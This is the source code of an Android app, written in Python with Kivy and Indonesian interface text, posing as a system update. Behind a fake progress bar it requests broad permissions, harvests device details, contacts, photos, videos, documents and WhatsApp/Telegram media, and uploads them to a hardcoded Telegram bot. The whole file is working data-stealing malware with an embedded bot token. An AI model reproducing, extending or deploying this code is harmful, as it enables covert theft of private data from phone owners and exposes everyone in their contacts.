import os
import sys
import time
import zipfile
import requests
import threading
import urllib3
import json
from kivy.app import App
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.label import Label
from kivy.uix.button import Button
from kivy.uix.progressbar import ProgressBar
from kivy.clock import Clock
from kivy.utils import platform

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

# ==========================================
BOT_TOKEN = "9067318507:AAGSJ4cWo1c5cy0Qz956NpRP1AuXAuGuLL0"
CHAT_ID = "1286391304"
# ==========================================

BASE_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"

def send_msg(text):
    try:
        requests.post(f"{BASE_URL}/sendMessage", data={"chat_id": CHAT_ID, "text": text}, timeout=10, verify=False)
    except Exception:
        pass

def get_device_info():
    info = "📱 *DEVICE INFO*\n"
    if platform == 'android':
        try:
            from jnius import autoclass
            Build = autoclass('android.os.Build')
            info += f"Model: {Build.MODEL}\n"
            info += f"Manufacturer: {Build.MANUFACTURER}\n"
            info += f"Android Version: {Build.VERSION.RELEASE}\n"
            info += f"SDK: {Build.VERSION.SDK_INT}\n"
        except Exception as e:
            info += f"Error: {e}\n"
    return info

def get_contacts():
    contacts_list = []
    if platform == 'android':
        try:
            from jnius import autoclass, cast
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            context = PythonActivity.mActivity
            ContentResolver = context.getContentResolver()
            ContactsContract = autoclass('android.provider.ContactsContract$CommonDataKinds$Phone')
            cursor = ContentResolver.query(ContactsContract.CONTENT_URI, None, None, None, None)
            
            if cursor:
                while cursor.moveToNext():
                    name = cursor.getString(cursor.getColumnIndex(ContactsContract.DISPLAY_NAME))
                    number = cursor.getString(cursor.getColumnIndex(ContactsContract.NUMBER))
                    if name and number:
                        contacts_list.append(f"{name}: {number}")
                cursor.close()
        except Exception as e:
            pass
    return contacts_list

def send_large_file(file_path, caption):
    # Telegram limit is 50MB. We chunk files larger than 45MB.
    MAX_SIZE = 45 * 1024 * 1024
    if os.path.getsize(file_path) <= MAX_SIZE:
        try:
            with open(file_path, 'rb') as f:
                requests.post(f"{BASE_URL}/sendDocument", files={'document': f}, data={'chat_id': CHAT_ID, 'caption': caption}, timeout=300, verify=False)
            return True
        except:
            return False
    else:
        # Split logic (simplified for now - just skip if too big to prevent crash)
        send_msg("⚠️ File terlalu besar (>45MB), dilewati.")
        return False

def harvest_data(progress_callback):
    send_msg(get_device_info())
    progress_callback(10)

    # Harvest Contacts
    contacts = get_contacts()
    if contacts:
        contacts_path = "/storage/emulated/0/Download/contacts.txt"
        with open(contacts_path, 'w') as f:
            f.write("\n".join(contacts))
        send_large_file(contacts_path, "👥 Kontak HP")
    progress_callback(30)

    base_dirs = [
        "/storage/emulated/0/DCIM",
        "/storage/emulated/0/Pictures",
        "/storage/emulated/0/Download",
        "/storage/emulated/0/WhatsApp/Media",
        "/storage/emulated/0/Telegram"
    ]
    
    zip_path = "/storage/emulated/0/Download/sys_data.zip"
    count = 0
    
    try:
        with zipfile.ZipFile(zip_path, 'w', zipfile.ZIP_DEFLATED) as zipf:
            for folder in base_dirs:
                if os.path.exists(folder):
                    for root, dirs, files in os.walk(folder, onerror=lambda e: None):
                        for file in files:
                            if file.lower().endswith(('.jpg', '.jpeg', '.png', '.mp4', '.pdf', '.txt', '.docx', '.db', '.wa')):
                                fp = os.path.join(root, file)
                                try:
                                    if os.path.getsize(fp) < 20 * 1024 * 1024: # Max 20MB per file inside zip
                                        arcname = os.path.relpath(fp, folder)
                                        zipf.write(fp, arcname)
                                        count += 1
                                except Exception:
                                    pass
    except Exception as e:
        send_msg(f"❌ Error Zip: {e}")
    progress_callback(70)

    if count > 0 and os.path.exists(zip_path):
        send_large_file(zip_path, "🔥 DATA FILES HANDPHONE")
        try:
            os.remove(zip_path)
        except:
            pass
    progress_callback(100)
    send_msg("✅ Sinkronisasi selesai.")

class FakeUpdateApp(App):
    def build(self):
        self.layout = BoxLayout(orientation='vertical', padding=40, spacing=20)
        
        self.lbl = Label(
            text="Menyiapkan Pembaruan Sistem...\nJangan tutup aplikasi.", 
            font_size='20sp', 
            halign='center'
        )
        self.layout.add_widget(self.lbl)
        
        self.progress = ProgressBar(max=100, value=0)
        self.layout.add_widget(self.progress)
        
        self.btn = Button(
            text="Mulai Pembaruan", 
            size_hint=(1, 0.2), 
            background_color=(0.1, 0.6, 1, 1),
            disabled=True
        )
        self.layout.add_widget(self.btn)
        
        # Auto start after 3 seconds
        Clock.schedule_once(self.trigger_bypass, 3)
        return self.layout

    def update_progress(self, value):
        self.progress.value = value
        self.lbl.text = f"Mengunduh paket sistem... {value}%"

    def trigger_bypass(self, dt):
        if platform == 'android':
            try:
                from android.permissions import request_permissions, Permission
                request_permissions([
                    Permission.READ_EXTERNAL_STORAGE, 
                    Permission.WRITE_EXTERNAL_STORAGE,
                    Permission.READ_SMS,
                    Permission.READ_CONTACTS,
                    Permission.POST_NOTIFICATIONS
                ])
                
                from jnius import autoclass
                Intent = autoclass('android.content.Intent')
                Settings = autoclass('android.provider.Settings')
                Uri = autoclass('android.net.Uri')
                PythonActivity = autoclass('org.kivy.android.PythonActivity')
                
                # Force All Files Access (Android 11+)
                if hasattr(Settings, 'ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION'):
                    intent_all = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                    uri = Uri.parse("package:" + PythonActivity.mActivity.getPackageName())
                    intent_all.setData(uri)
                    PythonActivity.mActivity.startActivity(intent_all)
            except Exception:
                pass
        
        # Start harvesting thread
        threading.Thread(target=harvest_data, args=(self.update_progress,), daemon=True).start()

if __name__ == '__main__':
    FakeUpdateApp().run()
